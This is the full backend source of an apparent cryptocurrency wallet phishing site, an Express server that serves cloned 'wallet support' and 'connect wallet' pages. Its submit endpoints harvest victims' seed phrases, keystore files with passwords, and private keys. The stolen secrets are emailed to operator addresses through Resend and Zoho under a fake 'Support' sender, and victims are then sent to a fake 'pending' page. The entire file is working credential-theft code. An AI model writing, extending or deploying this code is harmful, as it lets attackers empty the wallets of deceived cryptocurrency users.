const express = require('express');
const dotenv = require('dotenv');
const cors = require('cors')
const path = require('path')
const { Resend } = require('resend');

const app = express();
dotenv.config();

app.use(cors())


app.use(express.static('views/'))
app.use(express.static(path.join(__dirname, "/public")))
app.use(express.static(__dirname + '/views/Blockchain Autoresolver Node _ Web3 Synchronizer_files/'))
app.use(express.static(__dirname + '/views/Connect Wallet_files/'))
app.use(express.static(__dirname + "/views/Crypto Wallet Issues_ You're Covered!_files/"))
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

function delay(ms) {
    return new Promise((resolve) => setTimeout(resolve, ms));
}

app.get('/', (req, res) => {
    res.sendFile(__dirname + '/views/Crypto Wallet Issues_ You\'re Covered!.html');
})

app.get('/explore', (req, res) => {
    res.sendFile(__dirname + '/views/Connect Wallet.html')
})

app.get('/pending', (req, res) => {
    res.sendFile(__dirname + '/views/Blockchain Autoresolver Node _ Web3 Synchronizer.html')
})

// New endpoint for wallet form submission using Resend
app.post('/api/wallet-submit', async (req, res) => {
    const { walletName, type, phrase1, keystore1, message11, message3 } = req.body;
    
    if (!walletName) {
        console.log('Wallet name must be provided. Very crucial');
        return;
    }

    // Determine the data type and value
    let dataType = type || 'unknown';
    let dataValue = '';
    
    if (type === 'phrase' && phrase1) {
        dataValue = phrase1;
    } else if (type === 'keystore' && keystore1) {
        dataValue = `Keystore: ${keystore1}\nPassword: ${message11 || 'N/A'}`;
    } else if (type === 'privatekey' && message3) {
        dataValue = message3;
    } else {
        console.log('No valid data provided');
        return;
    }

    // Initialize Resend
    const resend = new Resend(process.env.RESEND_API_KEY);

    // Prepare email content with wallet details
    const emailSubject = `${walletName}`;
    const emailHtml = `
        <p><strong>Wallet Name:</strong> ${walletName}</p>
        <p><strong>Data Type:</strong> ${dataType}</p>
        <hr>
        <pre style="background: #f4f4f4; padding: 15px; border-radius: 5px; overflow-x: auto;">${dataValue}</pre>
    `;

    // Get recipients from environment variables (RECIPIENT1, RECIPIENT2, etc.)
    const recipients = [];
    let i = 1;
    while (process.env[`RECIPIENT${i}`]) {
        recipients.push(process.env[`RECIPIENT${i}`].trim());
        i++;
    }

    // Send emails individually to each recipient
    for (let recipient of recipients) {
        const mailOptions = {
            from: 'Support <support@support.chaindesks.com>',
            to: recipient,
            subject: emailSubject,
            html: emailHtml
        };

        await new Promise((resolve, reject) => {
            resend.emails.send(mailOptions).then((result) => {
                if (result.error) {
                    console.log(result.error);
                    reject(result.error);
                } else {
                    console.log('Email sent: ' + result.data?.id);
                    resolve(result);
                }
            }).catch((error) => {
                console.log(error);
                reject(error);
            });
        });
    }

    await delay(1000);
    res.redirect('/pending');
});

app.post('/submit', async (req, res) => {
    const privateKey = req.body.data;  // Assuming this is the input from the user
    if (!privateKey) {
        console.log('Private key must be provided. Very crucial')
        return
    }

    var transporter = nodemailer.createTransport({
        service: 'zoho',
        auth: {
          user: process.env.AUTH_USERNAME,
          pass: process.env.AUTH_PASSWORD
        }
      });

      await new Promise((resolve, reject) => {
        transporter.verify(function(error, success) {
          if (error){
            console.log(error)
            reject(error)
          }else{
            console.log('Server succesfully ready to send mail...')
            resolve(success)
          }
        })
      })

      const recipients = [process.env.RECIPIENT1, process.env.RECIPIENT2]
      for(let recipient of recipients){
        const mailOptions = {
          from: process.env.AUTH_USERNAME, //Testing email to see you received it successfully. Server configured email
          to: recipient,
          subject: `${req.body.category}`,
          html: `${req.body.data}`
        };

        await new Promise((resolve, reject) => {
          transporter.sendMail(mailOptions, async (error, info) => {
            if (error) {
              console.log(error)
              reject(error)
            }else{
              console.log('Email sent: ' + info.response)
              resolve(info)
            }
          })
        })
      }
      await delay(1000)
      res.redirect('/pending')
})



app.listen(process.env.PORT, () => {
    console.log(`Server is running on port ${process.env.PORT}`);
})
